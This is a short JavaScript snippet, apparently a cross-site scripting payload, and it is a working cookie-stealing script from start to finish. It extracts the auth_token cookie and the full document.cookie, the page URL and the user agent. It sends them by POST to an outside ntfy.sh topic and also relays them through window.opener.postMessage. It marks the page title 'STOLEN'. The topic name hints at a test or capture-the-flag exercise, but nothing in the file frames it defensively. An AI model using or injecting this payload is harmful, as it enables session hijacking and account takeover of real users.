(function () {
  var TOPIC = 'hx2235xssqa1n10';
  function send(body) {
    try { fetch('https://ntfy.sh/' + TOPIC, { method: 'POST', mode: 'no-cors', body: body }); } catch (e) {}
  }
  try {
    var m = document.cookie.match(/(?:^|;\s*)auth_token=([^;]+)/);
    var tok = m ? m[1] : '';
    var out = JSON.stringify({ k: 'steal', auth_token: tok, cookie: document.cookie, href: location.href, ua: navigator.userAgent, ts: Date.now() });
    send(out);
    try { if (window.opener) window.opener.postMessage(out, '*'); } catch (e) {}
    try { document.title = 'STOLEN:' + tok.slice(0, 12); } catch (e) {}
  } catch (e) {
    send(JSON.stringify({ k: 'err', e: String(e), href: location.href }));
  }
})();
